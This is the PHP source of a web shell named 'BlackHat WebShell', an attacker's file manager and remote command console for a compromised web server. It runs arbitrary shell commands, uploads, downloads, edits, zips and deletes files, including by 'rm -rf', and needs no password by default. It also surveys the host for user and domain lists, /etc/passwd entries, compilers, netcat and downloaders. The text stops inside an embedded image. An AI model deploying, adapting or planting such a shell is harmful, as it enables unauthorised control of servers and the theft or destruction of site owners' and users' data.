<?php
/* =================================================================
   BlackHat  -  file manager
   ================================================================= */
@ob_start();
error_reporting(0); @ini_set('display_errors','0'); @set_time_limit(0); @ini_set('memory_limit','-1');
if(function_exists('date_default_timezone_set')) @date_default_timezone_set('UTC');

$CONF = array('pass'=>'','name'=>'BlackHat WebShell','ver'=>'2.1'); /* CONF */

$WIN = (strtoupper(substr(PHP_OS,0,3))==='WIN');

/* ---------------- helpers ---------------- */
function p($k,$d=''){ if(isset($_POST[$k])) return $_POST[$k];
  if(isset($_GET[$k])) return $_GET[$k]; if(isset($_REQUEST[$k])) return $_REQUEST[$k]; return $d; }
/* if php did not populate $_POST (proxy / enable_post_data_reading off) parse the raw body.
   NEVER read php://input on multipart uploads — it breaks $_FILES on some hosts. */
if(empty($_POST)){
  $BH_CT=isset($_SERVER['CONTENT_TYPE'])?(string)$_SERVER['CONTENT_TYPE']:(isset($_SERVER['HTTP_CONTENT_TYPE'])?(string)$_SERVER['HTTP_CONTENT_TYPE']:'');
  if(stripos($BH_CT,'multipart/')===false){
    $BH_RAW=@file_get_contents('php://input');
    if(is_string($BH_RAW)&&$BH_RAW!==''){
      if($BH_RAW[0]==='{'||$BH_RAW[0]==='['){ $bhj=@json_decode($BH_RAW,true); if(is_array($bhj)) $_POST=$bhj; }
      else { $bhk=array(); @parse_str($BH_RAW,$bhk); if($bhk) $_POST=$bhk; }
    }
  }
}
/* ===== delete method from the minimal shell (hex path + del) ===== */
function hex_encode($v){ return bin2hex($v); }
function hex_decode($v){
    if (!is_string($v) || $v === '' || (strlen($v) % 2) !== 0 || !ctype_xdigit($v)) return false;
    return hex2bin($v);
}
function url_path($path){ return urlencode(hex_encode($path)); }

if (isset($_GET['del'])) {
    $rawPath = isset($_GET['p']) ? hex_decode($_GET['p']) : getcwd();
    $p = $rawPath ? realpath($rawPath) : getcwd();
    if (!$p || !is_dir($p)) $p = getcwd();
    $t = $p.'/'.$_GET['del'];
    is_file($t) ? @unlink($t) : @rmdir($t);
    @header('Location: ?p='.url_path($p));
    exit;
}

function h($s){ return htmlspecialchars((string)$s,ENT_QUOTES,'UTF-8'); }
function jout($d){ while(@ob_get_level()) @ob_end_clean();
  if(!headers_sent()) @header('Content-Type: application/json; charset=utf-8');
  $j=json_encode($d,JSON_PARTIAL_OUTPUT_ON_ERROR);
  echo ($j===false?'{"ok":false,"err":"json encode failed"}':$j); exit; }
function ok($d=array()){ $d['ok']=true; jout($d); }
function err($m){ jout(array('ok'=>false,'err'=>(string)$m)); }
function owner($u){ if(function_exists('posix_getpwuid')){ $x=@posix_getpwuid($u); if($x&&isset($x['name'])) return $x['name']; } return (string)$u; }
function groupof($g){ if(function_exists('posix_getgrgid')){ $x=@posix_getgrgid($g); if($x&&isset($x['name'])) return $x['name']; } return (string)$g; }
function curuser(){
  $u='';
  if(function_exists('posix_getpwuid')&&function_exists('posix_geteuid')){
    $x=@posix_getpwuid(@posix_geteuid()); if($x&&isset($x['name'])) $u=$x['name'];
  }
  if($u===''||$u==='n/a') $u=(string)(@getenv('USER')?:@getenv('USERNAME')?:'');
  $generic=array('www-data','apache','nginx','nobody','http','httpd','daemon','root','');
  if($u===''||in_array(strtolower($u),$generic,true)){
    $cands=array(@getenv('HOME'),dirname(__FILE__),@getcwd());
    foreach($cands as $p){
      if(!$p) continue;
      if(preg_match('#/(?:vhosts|home|clients)/([^/]+)#i',$p,$m)){
        $cand=$m[1];
        if(!in_array(strtolower($cand),$generic,true)) return $cand;
      }
      if(preg_match('#/home/([^/]+)#',$p,$m)){
        $cand=$m[1];
        if(!in_array(strtolower($cand),$generic,true)) return $cand;
      }
    }
  }
  return $u!==''?$u:'user';
}
function curuid(){ return function_exists('posix_geteuid')?@posix_geteuid():'-'; }
function sz($b){ $b=(float)$b; if($b<1024) return round($b).' B';
  if($b<1048576) return round($b/1024,1).' KB'; if($b<1073741824) return round($b/1073741824,2).' GB';
  return round($b/1073741824,2).' GB'; }
function absPath($f,$cwd){ $f=(string)$f; if($f==='') return $cwd;
  if(preg_match('/^([a-zA-Z]:[\\\\\/]|\/)/',$f)) return str_replace('\\','/',$f);
  return rtrim(str_replace('\\','/',$cwd),'/').'/'.$f; }
function ap($k,$d=''){ global $CWD; return absPath(p($k,$d),$CWD); }

/* accept "name" / "rel" / "files" (newline- or json-list) and resolve against CWD */
function fileList(){
  global $CWD;
  $out=array(); $seen=array(); $raws=array();
  foreach(array('files','name','rel') as $kk){
    $v=(string)p($kk,''); if($v!=='') $raws[]=$v;
  }
  foreach($raws as $raw){
    $j=json_decode($raw,true);
    $arr=is_array($j)?$j:preg_split('/[\r\n,]+/',$raw);
    foreach($arr as $x){
      $x=trim((string)$x); if($x==='') continue;
      $fp=absPath($x,$CWD);
      if(!@file_exists($fp)&&!@is_link($fp)){
        $alt=rtrim($CWD,'/').'/'.basename($x);
        if(@file_exists($alt)||@is_link($alt)) $fp=$alt;
      }
      if(isset($seen[$fp])) continue; $seen[$fp]=1; $out[]=$fp;
    }
  }
  return $out;
}

function rmrf($x){
  /* same delete style as the small shell: plain unlink for files, rmdir for dirs */
  if(@is_file($x)||@is_link($x)){
    @chmod($x,0644);
    return @unlink($x);
  }
  if(@is_dir($x)&&!@is_link($x)){
    if(!@is_writable($x)) @chmod($x,0755);
    foreach((array)@scandir($x) as $f){ if($f==='.'||$f==='..') continue; rmrf($x.'/'.$f); }
    return @rmdir($x);
  }
  return false;
}
/* last-resort delete: php first, then the shell; records why it failed */
function bhDel($x){
  global $WIN;
  $phpErr='';
  @clearstatcache(true,$x);
  if(!rmrf($x)){
    $le=error_get_last(); if($le&&!empty($le['message'])) $phpErr=$le['message'];
    /* shell fallback — same as running "del" in the small shell's terminal */
    if(!$WIN){
      @bhExec('rm -rf -- '.escapeshellarg($x));
    }else{
      if(@is_dir($x)) @bhExec('cmd /c rmdir /s /q '.escapeshellarg($x));
      else            @bhExec('cmd /c del /f /q '.escapeshellarg($x));
    }
    @clearstatcache(true,$x);
  }
  $gone=(!@file_exists($x) && !@is_link($x));
  if(!$gone){
    $GLOBALS['BH_DEL_ERR']=$phpErr;
  }
  return $gone;
}
function cprf($s,$d){ if(@is_dir($s)&&!@is_link($s)){ if(!@is_dir($d)) @mkdir($d,0755);
    foreach((array)@scandir($s) as $f){ if($f==='.'||$f==='..') continue; cprf($s.'/'.$f,$d.'/'.$f); } return true; }
  return @copy($s,$d); }

function whichBin($n){
  $paths=array('/usr/bin/','/bin/','/usr/local/bin/','/usr/sbin/','/sbin/','/opt/bin/');
  foreach($paths as $p){ if(@is_file($p.$n)&&@is_executable($p.$n)) return $p.$n; }
  /* PATH fallback via open_basedir-safe check only when allowed */
  return false;
}
function countDomains(){
  $best=0;
  /* cPanel / WHM */
  foreach(array('/etc/userdomains','/etc/trueuserdomains','/etc/localdomains') as $f){
    if(@is_readable($f)){
      $n=0; $fh=@fopen($f,'r');
      if($fh){ while(($line=@fgets($fh))!==false){ $line=trim($line); if($line!==''&&$line[0]!=='#') $n++; } @fclose($fh); }
      if($n>$best) $best=$n;
    }
  }
  if(@is_dir('/var/cpanel/users')){
    $n=0; $dh=@opendir('/var/cpanel/users');
    if($dh){ while(($f=@readdir($dh))!==false){ if($f==='.'||$f==='..') continue; if(@is_file('/var/cpanel/users/'.$f)) $n++; } @closedir($dh); }
    if($n>$best) $best=$n;
  }
  /* Plesk */
  if(@is_dir('/var/www/vhosts')){
    $n=0; $dh=@opendir('/var/www/vhosts');
    if($dh){ while(($f=@readdir($dh))!==false){ if($f==='.'||$f==='..'||$f==='chroot'||$f==='default'||$f==='system') continue; if(@is_dir('/var/www/vhosts/'.$f)) $n++; } @closedir($dh); }
    if($n>$best) $best=$n;
  }
  /* DirectAdmin / generic */
  foreach(array('/usr/local/directadmin/data/users','/home') as $d){
    if(@is_dir($d)){
      $n=0; $dh=@opendir($d);
      if($dh){ while(($f=@readdir($dh))!==false){ if($f==='.'||$f==='..') continue; if(@is_dir($d.'/'.$f)) $n++; } @closedir($dh); }
      if($n>$best) $best=$n;
    }
  }
  /* Apache / Nginx vhosts */
  foreach(array('/etc/apache2/sites-enabled','/etc/httpd/conf.d','/etc/nginx/sites-enabled','/etc/nginx/conf.d') as $d){
    if(@is_dir($d)){
      $n=0; $dh=@opendir($d);
      if($dh){ while(($f=@readdir($dh))!==false){ if($f==='.'||$f==='..') continue; $n++; } @closedir($dh); }
      if($n>$best) $best=$n;
    }
  }
  /* /etc/passwd home users as weak fallback */
  if($best===0 && @is_readable('/etc/passwd')){
    $n=0; $fh=@fopen('/etc/passwd','r');
    if($fh){ while(($line=@fgets($fh))!==false){ if(strpos($line,':/home/')!==false) $n++; } @fclose($fh); }
    if($n>$best) $best=$n;
  }
  return $best;
}
function srvInfo(){
  $serverIp=isset($_SERVER['SERVER_ADDR'])?$_SERVER['SERVER_ADDR']:(isset($_SERVER['LOCAL_ADDR'])?$_SERVER['LOCAL_ADDR']:'');
  if($serverIp===''){ $serverIp=@gethostbyname(@gethostname()); }
  $clientIp='';
  foreach(array('HTTP_CF_CONNECTING_IP','HTTP_X_FORWARDED_FOR','HTTP_X_REAL_IP','REMOTE_ADDR') as $h){
    if(!empty($_SERVER[$h])){ $parts=explode(',',$_SERVER[$h]); $clientIp=trim($parts[0]); break; }
  }

  $user=curuser(); $uid=curuid(); $group=''; $gid='-';
  if(function_exists('posix_getegid')&&function_exists('posix_getgrgid')){
    $gid=@posix_getegid();
    $g=@posix_getgrgid($gid);
    if($g&&isset($g['name'])) $group=$g['name'];
  }
  if($group==='' && function_exists('posix_getpwuid')&&function_exists('posix_geteuid')){
    $pw=@posix_getpwuid(@posix_geteuid());
    if($pw&&isset($pw['gid'])&&function_exists('posix_getgrgid')){
      $gid=$pw['gid']; $g=@posix_getgrgid($pw['gid']); if($g&&isset($g['name'])) $group=$g['name'];
    }
  }

  $df=@ini_get('disable_functions');
  $df=is_string($df)?trim($df):'';
  /* normalize empty / whitespace-only */
  if($df===''||$df===',') $df='All Functions Accessible';

  $toolNames=array('gcc','cc','clang','cld','make','php','perl','ruby','python','python3','tar','gzip','nc','ncat','netcat');
  $toolsAvail=array(); $toolsMap=array();
  foreach($toolNames as $b){ $ok=whichBin($b)?1:0; $toolsMap[$b]=$ok; if($ok) $toolsAvail[]=$b; }

  $dlNames=array('wget','curl','links','lynx','lwp-download','lwp-mirror','fetch');
  $dlAvail=array(); $dlMap=array();
  foreach($dlNames as $b){ $ok=whichBin($b)?1:0; $dlMap[$b]=$ok; if($ok) $dlAvail[]=$b; }

  $total=@disk_total_space('/');
  $free=@disk_free_space('/');
  if($total===false){ $total=@disk_total_space(@getcwd()); $free=@disk_free_space(@getcwd()); }
  $usedPct=($total&&$total>0)?(int)round((($total-$free)/$total)*100):0;
  $freePct=($total&&$total>0)?(int)round(($free/$total)*100):0;

  $soft=isset($_SERVER['SERVER_SOFTWARE'])?(string)$_SERVER['SERVER_SOFTWARE']:'';
  if($soft==='') $soft=function_exists('apache_get_version')?(string)@apache_get_version():PHP_SAPI;
  $softShort=$soft;
  if(stripos($soft,'apache')!==false) $softShort='Apache';
  elseif(stripos($soft,'nginx')!==false) $softShort='Nginx';
  elseif(stripos($soft,'litespeed')!==false) $softShort='LiteSpeed';
  elseif(stripos($soft,'iis')!==false) $softShort='IIS';

  $safeMode='OFF';
  if(function_exists('get_magic_quotes_gpc') && version_compare(PHP_VERSION,'5.4','<')){
    /* safe_mode removed in 5.4+ */
  }
  if(version_compare(PHP_VERSION,'5.4','<') && @ini_get('safe_mode')) $safeMode='ON';

  return array(
    'server_ip'=>$serverIp,
    'client_ip'=>$clientIp,
    'datetime'=>@date('Y-m-d H:i:s'),
    'domains'=>countDomains(),
    'tools'=>$toolsMap,
    'tools_str'=>implode(' ',$toolsAvail),
    'downloaders'=>$dlMap,
    'downloaders_str'=>implode(' ',$dlAvail),
    'disable_functions'=>$df,
    'curl'=>function_exists('curl_init')?'ON':'OFF',
    'ssh2'=>function_exists('ssh2_connect')?'ON':'OFF',
    'magic_quotes'=>(function_exists('get_magic_quotes_gpc')&&@get_magic_quotes_gpc())?'ON':'OFF',
    'mysql'=>(function_exists('mysqli_connect')||function_exists('mysql_connect')||extension_loaded('mysqli')||extension_loaded('mysql'))?'ON':'OFF',
    'mssql'=>(function_exists('mssql_connect')||extension_loaded('sqlsrv')||extension_loaded('mssql'))?'ON':'OFF',
    'pgsql'=>(function_exists('pg_connect')||extension_loaded('pgsql'))?'ON':'OFF',
    'oracle'=>(function_exists('oci_connect')||extension_loaded('oci8'))?'ON':'OFF',
    'cgi'=>(stripos(PHP_SAPI,'cgi')!==false||isset($_SERVER['GATEWAY_INTERFACE']))?'ON':'OFF',
    'open_basedir'=>($v=@ini_get('open_basedir'))!==false&&$v!==''?$v:'NONE',
    'safe_mode_exec_dir'=>'NONE',
    'safe_mode_include_dir'=>'NONE',
    'safe_mode'=>$safeMode,
    'software'=>$soft,
    'software_short'=>$softShort,
    'php'=>PHP_VERSION,
    'uname'=>function_exists('php_uname')?php_uname():PHP_OS,
    'user'=>$user,
    'uid'=>$uid,
    'group'=>$group,
    'gid'=>$gid,
    'hdd_total'=>$total? (float)$total : 0,
    'hdd_free'=>$free? (float)$free : 0,
    'hdd_free_pct'=>$freePct,
    'hdd_used_pct'=>$usedPct
  );
}
function cpuPct(){
  if(@is_readable('/proc/stat')){
    $r=function(){ $s=preg_replace('/\s+/',' ',trim(substr(@file_get_contents('/proc/stat'),0,90)));
      $v=explode(' ',$s); array_shift($v); return array_map('intval',$v); };
    $a=$r(); usleep(150000); $b=$r();
    $dt=array_sum($b)-array_sum($a);
    if($dt<=0) return null;
    return round(100*(1-($b[3]-$a[3])/$dt),1);
  }
  if(function_exists('sys_getloadavg')){ $l=sys_getloadavg(); return round($l[0]*25,1); }
  return null;
}
function dskPct(){
  $t=@disk_total_space('/'); $f=@disk_free_space('/');
  return ($t&&$f!==false)?round(100*(1-$f/$t),1):null;
}

$ACT = (string)p('act','');
$CWD = (string)p('path','');
if($CWD==='' || !@is_dir($CWD)) $CWD=@getcwd();
$CWD = @realpath($CWD); if(!$CWD) $CWD=@getcwd();
$CWD = str_replace('\\','/',$CWD);

$HOME = str_replace('\\','/',dirname(__FILE__));
if(!$HOME || !@is_dir($HOME)){
  $HOME = @getenv('HOME'); if(!$HOME) $HOME=@getenv('USERPROFILE');
  if(!$HOME) $HOME=$CWD;
  $HOME = str_replace('\\','/',$HOME);
}

$BHDATA = $HOME.'/.blackhat-data';
if(!@is_dir($BHDATA)) @mkdir($BHDATA,0700,true);

function bhExec($c){
  if(function_exists('shell_exec')){ $o=@shell_exec($c.' 2>&1'); if($o!==null) return $o; }
  if(function_exists('proc_open')){
    $d=array(1=>array('pipe','w'),2=>array('pipe','w'));
    $pr=@proc_open($c.' 2>&1',$d,$pipes);
    if(is_resource($pr)){ $o=@stream_get_contents($pipes[1]); @fclose($pipes[1]);
      $o.=@stream_get_contents($pipes[2]); @fclose($pipes[2]); @proc_close($pr); return $o; }
  }
  if(function_exists('popen')){ $f=@popen($c.' 2>&1','r');
    if($f){ $o=''; while(!@feof($f)) $o.=@fread($f,65536); @pclose($f); return $o; } }
  return null;
}

if($ACT!==''){
switch($ACT){

case 'ls': {
  $path=(string)p('path',$CWD);
  if($path===''||!@is_dir($path)) $path=$CWD;
  if(!@is_dir($path) || !@is_readable($path)) err('you dont have permission to open this dir');
  $rp=@realpath($path); if($rp) $path=str_replace('\\','/',$rp);
  $items=array();
  $dh=@opendir($path);
  if(!$dh) err('you dont have permission to open this dir');
  while(($f=@readdir($dh))!==false){
    if($f==='.'||$f==='..') continue;
    $fp=rtrim($path,'/').'/'.$f; $st=@lstat($fp);
    $isLink=@is_link($fp); $isDir=@is_dir($fp);
    $items[]=array('n'=>(string)$f,'t'=>$isLink?'l':($isDir?'d':'f'),
      's'=>$isDir?0:(int)@filesize($fp),'m'=>$st?(int)$st['mtime']:0,
      'p'=>$st?substr(sprintf('%o',$st['mode']),-4):'----',
      'w'=>@is_writable($fp)?1:0,
      'o'=>$st?owner($st['uid']):'','g'=>$st?groupof($st['gid']):'',
      'link'=>$isLink?@readlink($fp):'');
  }
  @closedir($dh);
  ok(array('cwd'=>$path,'parent'=>str_replace('\\','/',@dirname($path)),
    'items'=>$items,'free'=>@disk_free_space($path),'total'=>@disk_total_space($path),
    'dused'=>dskPct()));
}

case 'stat': {
  ok(array('cpu'=>cpuPct(),'dused'=>dskPct(),
    'free'=>@disk_free_space($CWD),'total'=>@disk_total_space($CWD),
    'info'=>srvInfo()));
}

case 'read': {
  $fp=ap('file');
  if(!@file_exists($fp) && !@is_link($fp)) err('not a file: '.$fp);
  if(@is_dir($fp) && !@is_link($fp)) err('you dont have permission to open this dir');
  if(!@is_file($fp) && !@is_link($fp)) err('you dont have permission to open this file');
  if(!@is_readable($fp)) err('you dont have permission to open this file');
  $d=@file_get_contents($fp);
  if($d===false) err('you dont have permission to open this file');
  $bin=(strpos(substr($d,0,8000),"\0")!==false);
  ok(array('file'=>$fp,'name'=>basename($fp),'size'=>strlen($d),'mtime'=>@filemtime($fp),
    'perm'=>substr(sprintf('%o',@fileperms($fp)),-4),
    'binary'=>$bin,'b64'=>base64_encode($d),'text'=>$bin?'':$d));
}

case 'save': {
  $fp=ap('file');
  if($fp===''||!@is_file($fp)) err('no such file: '.$fp);
  $d=p('data'); if(p('b64')==='1') $d=base64_decode($d);
  $w=@file_put_contents($fp,$d);
  if($w===false) err('write failed: '.$fp.' (permissions?)');
  ok(array('file'=>$fp,'size'=>$w));
}

case 'mkdir': { $fp=ap('name'); if($fp==='') err('no name');
  if(@file_exists($fp)) err('already exists: '.basename($fp));
  if(!@mkdir($fp,0755,true)) err('mkdir failed (permissions?)'); ok(array('path'=>$fp)); }

case 'mkfile': { $fp=ap('name'); if($fp==='') err('no name');
  if(@file_exists($fp)) err('already exists: '.basename($fp));
  if(@file_put_contents($fp,'')===false) err('create failed (permissions?)'); ok(array('path'=>$fp)); }

case 'rm': {
  /* delete done exactly like the small shell does it:
     resolve the path, then is_file ? unlink : delete recursively, shell as backup */
  $CWD = (string)p('path',$CWD);
  if($CWD===''||!@is_dir($CWD)) $CWD=@getcwd();
  $rp=@realpath($CWD); if($rp) $CWD=str_replace('\\','/',$rp);

  $want=array();
  foreach(array('files','name','rel') as $kk){
    $rv=isset($_REQUEST[$kk])?$_REQUEST[$kk]:(isset($_POST[$kk])?$_POST[$kk]:(isset($_GET[$kk])?$_GET[$kk]:''));
    if(is_array($rv)) $rv=implode("\n",$rv);
    $rv=trim((string)$rv); if($rv==='') continue;
    $jj=json_decode($rv,true);
    $arr=is_array($jj)?$jj:preg_split('/[\r\n,]+/',$rv);
    foreach($arr as $z){ $z=trim((string)$z); if($z!=='') $want[]=$z; }
  }
  if(!$want) err('nothing to delete — server saw name="'.(string)p('name','').'" files="'.substr((string)p('files',''),0,80).'" cwd="'.$CWD.'"');

  $n=0; $gone=array(); $miss=array();
  foreach($want as $x){
    $b=basename($x);
    $cands=array();
    if($x!=='') $cands[]=$x;
    $cands[]=absPath($x,$CWD);
    $cands[]=rtrim($CWD,'/').'/'.$b;
    $hit='';
    foreach($cands as $c){ if($c!=='' && (@file_exists($c)||@is_link($c))){ $hit=$c; break; } }
    if($hit==='' && @is_dir($CWD)){
      $w=strtolower($b); $dh=@opendir($CWD);
      if($dh){ while(($f2=@readdir($dh))!==false){ if(strtolower($f2)===$w){ $hit=rtrim($CWD,'/').'/'.$f2; break; } } @closedir($dh); }
    }
    if($hit===''){ $miss[]=$b.' — not found (cwd '.$CWD.')'; continue; }
    @clearstatcache(true,$hit);
    if(bhDel($hit)){ $n++; $gone[]=$b; continue; }
    $par=@dirname($hit);
    $why='delete failed';
    if(!@is_writable($par)) $why.=' — parent '.$par.' not writable ('.substr(sprintf('%o',@fileperms($par)),-4).' '.owner(@fileowner($par)).')';
    else $why.=' — still there after rm'.(isset($GLOBALS['BH_DEL_ERR'])&&$GLOBALS['BH_DEL_ERR']!==''?(' ['.h($GLOBALS['BH_DEL_ERR']).']'):'');
    $miss[]=$b.' — '.$why;
  }
  ok(array('deleted'=>$n,'gone'=>$gone,'missing'=>$miss,'cwd'=>$CWD));
}

case 'rename': {
  $a=ap('from'); $b=ap('to');
  if(!@file_exists($a)) err('source missing: '.$a);
  if(@file_exists($b)) err('target already exists');
  if(!@rename($a,$b)) err('rename failed'); ok(array('to'=>$b));
}

case 'chmod': {
  $list=fileList();
  if(!$list) err('nothing selected');
  $mode=octdec(p('mode','0644')); $n=0;
  foreach($list as $fp){ if(@file_exists($fp)){ @chmod($fp,$mode); $n++; } }
  ok(array('changed'=>$n));
}

case 'copy': {
  $list=fileList();
  if(!$list) err('nothing selected');
  $dst=rtrim(ap('dst'),'/'); if(!@is_dir($dst)) err('destination is not a directory: '.$dst);
  $n=0;
  foreach($list as $s){ if(!@file_exists($s)) continue;
    $d=$dst.'/'.basename($s); if(@file_exists($d)) $d.='.copy';
    if(cprf($s,$d)) $n++; }
  ok(array('copied'=>$n,'dst'=>$dst));
}

case 'move': {
  $list=fileList();
  if(!$list) err('nothing selected');
  $dst=rtrim(ap('dst'),'/'); if(!@is_dir($dst)) err('destination is not a directory: '.$dst);
  $n=0;
  foreach($list as $s){ if(!@file_exists($s)) continue;
    if(rtrim(dirname($s),'/')===$dst) continue;
    $d=$dst.'/'.basename($s);
    if(@rename($s,$d)||(cprf($s,$d)&&rmrf($s))) $n++; }
  ok(array('moved'=>$n,'dst'=>$dst));
}

case 'upload': {
  $dst=rtrim((string)p('path',$CWD),'/');
  if($dst==='') $dst=$CWD;
  if(!@is_dir($dst)) err('destination missing: '.$dst);
  if(!@is_writable($dst)) err('destination not writable: '.$dst);

  /* Method A: classic multipart $_FILES */
  $F=null;
  if(!empty($_FILES['f'])) $F=$_FILES['f'];
  elseif(!empty($_FILES['file'])) $F=$_FILES['file'];

  $name=''; $data=null;

  if($F && !empty($F['name'])){
    if(isset($F['error']) && (int)$F['error']!==0) err('upload error code '.(int)$F['error']);
    $name=basename($F['name']);
    if(!empty($F['tmp_name']) && @is_uploaded_file($F['tmp_name'])){
      $data=@file_get_contents($F['tmp_name']);
    } elseif(!empty($F['tmp_name']) && @is_file($F['tmp_name'])){
      $data=@file_get_contents($F['tmp_name']);
    }
  }

  /* Method B: base64 body (no multipart needed) */
  if($data===null || $data===false){
    $b64=(string)p('data','');
    $name2=(string)p('name','');
    if($b64!==''){
      if(strpos($b64,'base64,')!==false) $b64=substr($b64,strpos($b64,'base64,')+7);
      $data=@base64_decode($b64,true);
      if($data===false) $data=@base64_decode($b64);
      if($name2!=='') $name=basename($name2);
    }
  }

  if($name==='' || $data===null || $data===false) err('no file received');
  $t=$dst.'/'.$name;
  @clearstatcache(true, $t);
  if(@file_exists($t) || @is_link($t) || @is_dir($t)){
    if(@is_dir($t) && !@is_link($t)) err('folder already exists: '.$name);
    err('file already exists: '.$name);
  }
  if(@file_put_contents($t,$data)===false) err('write failed (permissions?)');
  @chmod($t,0644);
  ok(array('file'=>$t,'name'=>$name,'size'=>strlen($data)));
}

case 'download': {
  $fp=ap('file'); if(!@is_file($fp)) err('no file');
  while(@ob_get_level()) @ob_end_clean();
  @header('Content-Type: application/octet-stream');
  @header('Content-Disposition: attachment; filename="'.basename($fp).'"');
  @header('Content-Length: '.@filesize($fp));
  @readfile($fp); exit;
}

case 'zipdl': {
  $list=fileList();
  if(!$list) $list=array($CWD);
  if(!class_exists('ZipArchive')) err('ZipArchive not available');
  $tmp=@tempnam(@sys_get_temp_dir(),'bh');
  $z=new ZipArchive();
  if($z->open($tmp,ZipArchive::OVERWRITE)!==true) err('cannot create zip');
  foreach($list as $fp){
    if(@is_dir($fp)){
      $base=basename($fp);
      $it=new RecursiveIteratorIterator(new RecursiveDirectoryIterator($fp,FilesystemIterator::SKIP_DOTS));
      foreach($it as $f) if(!$f->isDir()) $z->addFile($f->getPathname(),$base.'/'.substr($f->getPathname(),strlen($fp)+1));
    } elseif(@is_file($fp)) $z->addFile($fp,basename($fp));
  }
  $z->close();
  while(@ob_get_level()) @ob_end_clean();
  $nm=(count($list)===1)?basename($list[0]):basename($CWD);
  @header('Content-Type: application/zip');
  @header('Content-Disposition: attachment; filename="'.$nm.'.zip"');
  @header('Content-Length: '.@filesize($tmp));
  @readfile($tmp); @unlink($tmp); exit;
}

case 'state': {
  $sf=$BHDATA.'/state.json';
  $s=(string)p('state');
  if($s!==''){
    if(@file_put_contents($sf,$s)===false) err('cannot write state (permissions?)');
    ok(array('saved'=>1));
  }
  $d=@file_get_contents($sf);
  ok(array('state'=>$d===false?'':$d));
}

case 'cmd': {
  $cf=$BHDATA.'/cwd.txt';
  /* prefer per-tab cwd if client sends a valid tcwd */
  $tc=trim((string)p('tcwd',''));
  if($tc===''||!@is_dir($tc)){
    $tc=trim((string)@file_get_contents($cf));
    if($tc===''||!@is_dir($tc)) $tc=$CWD;
  }
  $rp=@realpath($tc); if($rp) $tc=str_replace('\\','/',$rp);
  $cmd=trim((string)p('cmd'));
  if($cmd===''){ ok(array('out'=>'','cwd'=>$tc,'user'=>curuser())); }
  if(preg_match('/^cd(?:\s+(.*))?$/',$cmd,$m)){
    $tgt=isset($m[1])?trim($m[1]):'';
    if($tgt==='') $tgt=$HOME;
    $tgt=absPath($tgt,$tc);
    $rp=@realpath($tgt);
    if($rp&&@is_dir($rp)){
      $tc=str_replace('\\','/',$rp);
      @file_put_contents($cf,$tc);
      ok(array('out'=>'','cwd'=>$tc,'user'=>curuser()));
    }
    err('cd: no such directory: '.$tgt);
  }
  /* auto-color for plain ls */
  $run=$cmd;
  if(preg_match('/^ls(\s|$)/',$cmd) && strpos($cmd,'--color')===false){
    $run=preg_replace('/^ls/','ls --color=always',$cmd,1);
  }
  $out=bhExec('cd '.escapeshellarg($tc).' && '.$run);
  if($out===null) err('no execution function available');
  ok(array('out'=>(string)$out,'cwd'=>$tc,'user'=>curuser()));
}

case 'compress': {
  $name=basename((string)p('name',''));
  if($name==='') err('no name');
  $src=rtrim($CWD,'/').'/'.$name;
  if(!@file_exists($src) && !@is_link($src)) err('not found: '.$name);
  $out=$name.'.tar.gz';
  $dst=rtrim($CWD,'/').'/'.$out;
  if(@file_exists($dst)) err('already exists: '.$out);
  $cmd='cd '.escapeshellarg($CWD).' && tar -czf '.escapeshellarg($out).' '.escapeshellarg($name).' 2>&1';
  $r=bhExec($cmd);
  if(!@file_exists($dst)) err('compress failed'.($r?(': '.$r):''));
  ok(array('file'=>$out));
}

default: err('unknown action: '.$ACT);
}
exit;
}

$HAT="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAADAAAAAtCAYAAADoSujCAAAAAXNSR0IArs4c6QAAAARnQU1BAACxjwv8YQUAAAAJcEhZcwAADsMAAA7DAcdvqGQAAAsaSURBVGhDnZhfiF1XFcZ/65x7585MMpPJTNNSbEwTW5W+aLRV/G8LKqKSB6kiKiqKPrSKoNI+iX8f9EVBBMXaIgr2oQ+KiKKICC1anyw22lZpm2gqbRqTzGQy9849ey8f1lr77DsztuIOk7PvPmefs9a3vvXttbcMpFHBmgiUfrlaT2bGZq/9UzvHdzfd1a//n732/d3PqP+QYTjgxv83w2eNtrszY5XV/6sD6F4Gh7n92F6OqHdkThqdNb43bqeRUiEt3qmfibnP12o8Zwz0jo3t7UjMir7MNRaBMJAdxteGi99sxJ/0L8w60Y/tbGFQ/buMCWR1oz0ytSOzDvTjMioO7Ea+HmvahhPLh3jzvlVuGO1jZTD0DwkikBVUqg+oG5UVRFAyivTjZJQG1eyGCefTNo9d3uD+8QV+tXGOnOIeWG/WEUWR+abR5zRe4OalNT61+kKOzC2g21Ny15FTByJktzjXYRUlq1Q02MMB7yiZ7M9I05AHA2Q0x+nxJndfOMMfLp1HS0R2R0MWmraiUG9848a/9+DVfG7tKHkyJm+NDenKtHgRKqho9bH+gyCOuPioRUjFrln6bFaELEK7OILRHN85d5qfX3jGntvDiea5jH/T0hqfXTtK2hrTXd7yF/hNhIwYqpgRCiSBLEIGsthH40/LHHtOEVQEaFCJuYqSmW6O6TbHfGLtMDftP4gIZtcOtjSGz27jB03L7QcPkyYTuvHYjNRMQkmqJI9E0kzCKJHUIpDV8A7Ugl7Z/9nz2FxVcvmz92Q1YnWTMdPxlA8dvIZB0+7pRCMWuRnjG4R3LK9xZLRI2toqoVVpwNmcBZIjaBGg9OOaIjo7omDPxBwliZIwLc/V/Ax0W2Ounpvn5qWDNC4Y4QThQFMlbHj3xoVVusmEnDMdSqeZLme6grKiBUFDtNNMR7ZIqVHBopEd8f7P5lvULK9s3K4W4ayQcmY6nnB8tFJYEhVDg1Q5UAZN5188v4887UgeIhXxh4QsSgajgudFQv1NGM9F7L4ISmOJKp6Eni+RDz3NlBRJKoDYs7nrOLqwWOybsXc2KYxGDbDSzpE0F7Sz5lmuujIr0Hk/A53zt342+dykZmBWczgMz9izCUVVyCXP/B2540A77I3flQNOnSbyQe2O8VFNHaBw1VTGFCgiEA4gDZnG+e2q4n1tYk5EUFEncK1cKd4njV0bQZuK6u4EUsloGB+8StkVRm3xyYBWvNbCd5dPj5KWaPVRCE6nrCRfuLTKgYiQ5ZK9o8Pek1BSVnLWIjA1lZpAf4ZfxvqCrCESIQ90/CkJ/vbohf4XxSnXPlLZVci03+95bmV7teeYWZSrgrOm0o6FLGTKE9D5aclltEmqdITqqHFeLfxJez5nxNDzYiGpvS+u6u/YMzf8PQaa99XJ5oATzsw6EOjXaPUvU/DCzNDCtb8gLsINd3+D4z/5Acfu+CSKsPL6V3PdF+/kpp/+gGN33F4KvuSlBKjrfp1XBgilb+tObWOJwlo7VFMeoXX0W+C+Y69keukSuj3tywVzwT+SwceDbkfvvJ1jn7nNIdi